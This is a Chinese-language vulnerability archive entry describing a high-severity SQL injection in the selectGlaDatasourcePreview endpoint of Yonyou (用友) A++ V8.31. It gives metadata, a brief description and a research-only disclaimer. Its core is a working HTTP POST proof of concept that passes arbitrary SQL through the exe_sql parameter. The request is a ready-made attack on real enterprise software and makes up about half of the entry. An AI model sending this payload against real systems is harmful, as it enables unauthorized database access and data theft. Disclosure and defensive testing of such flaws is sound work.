---
title: 用友A++ V8.31 selectGlaDatasourcePreview SQL注入漏洞
cve: ''
severity: 高危
type: Injection
vendor: 用友
product: 用友A++
published: '2024-07-27'
poc: Public
language: http
source: https://isecurity.huawei.com/security/wiki/ips/detail?threatId=752440
biupoc_url: https://poc.biu.life/ti/0kQ6QRxNJuDiMBXR2DSc4DcD0vKPr3bRZe2gBQG3_uUWFNN3zlO24Krj74O14KwFkPJ2QxyYpg0cN2p0xuoUeEZI2o9b4uhW7uiKmU7yEzv__2A
references: []
---

# 用友A++ V8.31 selectGlaDatasourcePreview SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0kQ6QRxNJuDiMBXR2DSc4DcD0vKPr3bRZe2gBQG3_uUWFNN3zlO24Krj74O14KwFkPJ2QxyYpg0cN2p0xuoUeEZI2o9b4uhW7uiKmU7yEzv__2A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：Injection
- **影响产品**：用友A++
- **收录日期**：2024-07-27
- **PoC 状态**：Public

## 描述

用友A++存在sql注入漏洞，此漏洞是由于selectGlaDatasourcePreview接口对用户提供的数据验证不足导致的。

## PoC

```http
POST /gla/dataSource/selectGlaDatasourcePreview HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 72
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2227.0 Safari/537.36

exe_sql=SELECT%2011*11&pageNumber=1&pageSize=10&exe_param=11,1,11,1,11,1
```

独立文件：[`pocs/2024/2024_用友a-v8-31-selectgladatasourcepreview-sql注入漏洞.http`](../../pocs/2024/2024_用友a-v8-31-selectgladatasourcepreview-sql注入漏洞.http)


## 参考链接

- 来源：https://isecurity.huawei.com/security/wiki/ips/detail?threatId=752440
- 无
